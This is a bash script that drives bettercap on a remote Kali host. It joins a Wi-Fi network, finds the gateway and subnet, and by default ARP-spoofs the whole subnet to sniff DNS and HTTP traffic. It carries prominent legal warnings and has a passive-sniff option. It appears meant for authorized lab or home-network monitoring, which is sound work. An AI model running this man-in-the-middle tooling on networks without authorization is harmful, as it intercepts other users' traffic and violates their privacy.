#!/usr/bin/env bash
#
# ============================================================================
#  LEGAL / ETHICAL WARNING - READ BEFORE RUNNING
# ============================================================================
#  This script orchestrates bettercap to ARP-spoof and sniff DNS/HTTP traffic
#  on a LAN segment. ARP spoofing intercepts other devices' traffic and is a
#  MITM attack.
#
#  Only run this on networks you personally own, or for which you have
#  explicit written authorization (lab, home LAN you control, CTF range,
#  paid engagement). Running it on any other network - including
#  university / dorm / workplace / coffee-shop Wi-Fi - is illegal in most
#  jurisdictions (CFAA in the US; Computer Misuse Act in the UK; similar
#  laws elsewhere) regardless of intent.
#
#  The `--no-spoof` flag runs passive sniffing only (no ARP spoof). Prefer
#  that mode unless you have a specific reason not to.
# ============================================================================
#
# Run bettercap on a remote capture host as a MITM "router":
#   - Joins the host's wlan0 to your Wi-Fi (one-time, password prompted securely)
#   - Installs bettercap via apt if needed
#   - Discovers the gateway / subnet
#   - Starts bettercap with arp.spoof + DNS sniffer
#
# Ctrl-C in your terminal stops bettercap and restores ARP tables.
#
# Usage:
#   export KALI_HOST=192.168.1.100              # set to your capture host IP
#   ./scripts/start_bettercap.sh                # auto: prompt for SSID + pw if needed
#   ./scripts/start_bettercap.sh --ssid "MyWifi"
#   ./scripts/start_bettercap.sh --targets 192.168.1.50,192.168.1.60   # narrower
#   ./scripts/start_bettercap.sh --no-spoof     # just sniff, no MITM
set -euo pipefail

KALI_USER="${KALI_USER:-kali}"
KALI_HOST="${KALI_HOST:?set KALI_HOST to the IP of your capture host, e.g. export KALI_HOST=192.168.1.100}"
KALI_KEY="${KALI_KEY:-$HOME/.ssh/id_kali}"
KALI_PATH="${KALI_PATH:-/home/kali/networkchart}"
INTERFACE="${INTERFACE:-wlan0}"

SSID=""
TARGETS=""
NO_SPOOF=0

while [[ $# -gt 0 ]]; do
    case "$1" in
        --ssid)        SSID="$2"; shift 2 ;;
        -t|--targets)  TARGETS="$2"; shift 2 ;;
        --no-spoof)    NO_SPOOF=1; shift ;;
        -h|--help)     sed -n '2,15p' "$0"; exit 0 ;;
        *) echo "unknown arg: $1" >&2; exit 1 ;;
    esac
done

SSH="ssh -i $KALI_KEY $KALI_USER@$KALI_HOST"
SSH_T="ssh -tt -i $KALI_KEY $KALI_USER@$KALI_HOST"

step() { printf "\n[bettercap] %s\n" "$*"; }
fail() { printf "\n[bettercap] ERROR: %s\n" "$*" >&2; exit 1; }

# --- 1. ssh sanity -------------------------------------------------------
step "verifying ssh to $KALI_HOST"
$SSH 'true' 2>/dev/null || fail "cannot ssh to $KALI_USER@$KALI_HOST with $KALI_KEY"

# --- 2. wlan0 + Wi-Fi association ---------------------------------------
step "checking $INTERFACE state on Kali"
# Force managed mode in case a previous run left the interface in monitor mode.
# All four sudo commands (rfkill, ip, iw) are NOPASSWD on this Kali.
$SSH "
    sudo /usr/sbin/rfkill unblock wifi 2>/dev/null || true
    sudo /usr/sbin/ip link set $INTERFACE down 2>/dev/null || true
    sudo /usr/sbin/iw dev $INTERFACE set type managed 2>/dev/null || true
    sudo /usr/sbin/ip link set $INTERFACE up 2>/dev/null || true
    sleep 1
"

WLAN_IP=$($SSH "ip -4 -br addr show $INTERFACE 2>/dev/null | awk '{print \$3}'")
if [[ -z "$WLAN_IP" ]]; then
    step "$INTERFACE has no IP - need to join a Wi-Fi network"
    if [[ -z "$SSID" ]]; then
        printf "Wi-Fi SSID for Kali to join: "
        read -r SSID
        [[ -z "$SSID" ]] && fail "no SSID given"
    fi
    if [[ -z "${WIFI_PASS:-}" ]]; then
        printf "Wi-Fi password for '%s' (input hidden): " "$SSID"
        # -s = silent, no echo. Local read, never leaves this shell.
        read -rs WIFI_PASS
        echo
        [[ -z "$WIFI_PASS" ]] && fail "no password given"
    fi
    step "joining '$SSID' (you'll be prompted for sudo password once)"
    # rescan + connect in ONE ssh -tt session so the sudo timestamp persists.
    # The wifi password is sent over the encrypted ssh channel; on Kali it
    # lives only in the nmcli argv for the connect call (single-user VM).
    # We also lower the route-metric below eth0's so the real internet route
    # wins over the host-only VM bridge's phantom default route.
    $SSH_T "
        set -e
        sudo nmcli device wifi rescan ifname $INTERFACE 2>/dev/null || true
        for i in 1 2 3 4 5; do
            if sudo nmcli -t -f SSID device wifi list ifname $INTERFACE | grep -Fxq '$SSID'; then break; fi
            sleep 2
        done
        sudo nmcli dev wifi connect '$SSID' password '$WIFI_PASS' ifname $INTERFACE
        sudo nmcli connection modify '$SSID' ipv4.route-metric 50
        sudo nmcli connection up '$SSID'
    " || fail "failed to join Wi-Fi"
    unset WIFI_PASS
    sleep 2
    WLAN_IP=$($SSH "ip -4 -br addr show $INTERFACE 2>/dev/null | awk '{print \$3}'")
    [[ -z "$WLAN_IP" ]] && fail "still no IP on $INTERFACE after connect"
fi
step "$INTERFACE has $WLAN_IP"

# --- 3. confirm gateway is reachable ------------------------------------
# We don't actually need WAN internet for the MITM to work; we need the
# real LAN gateway to be reachable so bettercap can ARP-spoof against it.
step "checking $INTERFACE gateway is reachable"
GW=$($SSH "ip -4 route show default dev $INTERFACE 2>/dev/null | awk '{print \$3}' | head -1")
if [[ -z "$GW" ]]; then
    fail "no default gateway on $INTERFACE"
fi
if ! $SSH "
    for i in 1 2 3 4 5; do
        ping -W 2 -c 1 $GW >/dev/null 2>&1 && exit 0
        sleep 1
    done
    exit 1
"; then
    fail "gateway $GW unreachable from $INTERFACE"
fi

# --- 4. install bettercap if missing -------------------------------------
if ! $SSH 'command -v bettercap >/dev/null 2>&1'; then
    step "installing bettercap on Kali (apt, recommends skipped)"
    # Skip bettercap-caplets (Recommends) - one of its mirrors is flaky and we
    # ship our own caplet. The bettercap binary is the only thing we actually need.
    $SSH_T "sudo apt-get install -y --no-install-recommends bettercap" || \
        fail "apt install failed"
fi
BETTERCAP_VER=$($SSH 'bettercap -version 2>&1 | head -1')
step "found $BETTERCAP_VER"

# --- 5. detect gateway + subnet -----------------------------------------
GATEWAY=$($SSH "ip -4 route show default dev $INTERFACE 2>/dev/null | awk '{print \$3}' | head -1")
# IMPORTANT: convert host_addr/mask -> network/mask. ip -o gives .189/24,
# bettercap interprets that as just the single .189 address. We need
# 192.168.1.0/24 instead so the spoof actually targets the whole subnet.
SUBNET=$($SSH "ip -4 -o addr show $INTERFACE 2>/dev/null | awk '{print \$4}' | head -1 | python3 -c 'import sys, ipaddress; print(ipaddress.ip_interface(sys.stdin.read().strip()).network)'")
[[ -z "$GATEWAY" ]] && fail "could not detect gateway on $INTERFACE"
[[ -z "$SUBNET" ]] && fail "could not detect subnet on $INTERFACE"

# --- 6. push the caplet --------------------------------------------------
step "pushing bettercap caplet"
scp -q -i "$KALI_KEY" "$(dirname "$0")/bettercap-router.cap" \
    "$KALI_USER@$KALI_HOST:/tmp/bettercap-router.cap"

# --- 7. summary ----------------------------------------------------------
ACTION_DESC="ARP-spoof"
SPOOF_TARGETS="${TARGETS:-$SUBNET}"
[[ "$NO_SPOOF" == "1" ]] && { ACTION_DESC="passive sniff"; SPOOF_TARGETS="(none)"; }

cat <<EOF

================================================================
  bettercap MITM router on Kali
  ----------------------------------------------------------------
  interface     : $INTERFACE  ($WLAN_IP)
  gateway       : $GATEWAY
  subnet        : $SUBNET
  mode          : $ACTION_DESC
  spoof targets : $SPOOF_TARGETS
  caplet        : /tmp/bettercap-router.cap
================================================================

  >>> ONLY run this on networks you own or have written permission
  >>> to monitor. ARP spoofing on a network you don't own is illegal
  >>> in most jurisdictions.

  Press Ctrl-C to stop bettercap; ARP tables will be restored
  automatically (arp.spoof.skip_restore=false in the caplet).

EOF

# --- 8. launch bettercap -------------------------------------------------
# bettercap -iface wlan0 -eval "set arp.spoof.targets <subnet>; include /tmp/bettercap-router.cap"
# We sneak the targets in via -eval so the caplet stays generic.
EVAL="set net.recon.if $INTERFACE; set arp.spoof.targets $SPOOF_TARGETS"
[[ "$NO_SPOOF" == "1" ]] && CAPLET_LINE="" || CAPLET_LINE="; include /tmp/bettercap-router.cap"

exec ssh -tt -i "$KALI_KEY" "$KALI_USER@$KALI_HOST" \
    "sudo -p '[sudo] password for kali: ' bettercap -iface $INTERFACE -eval \"$EVAL$CAPLET_LINE\""
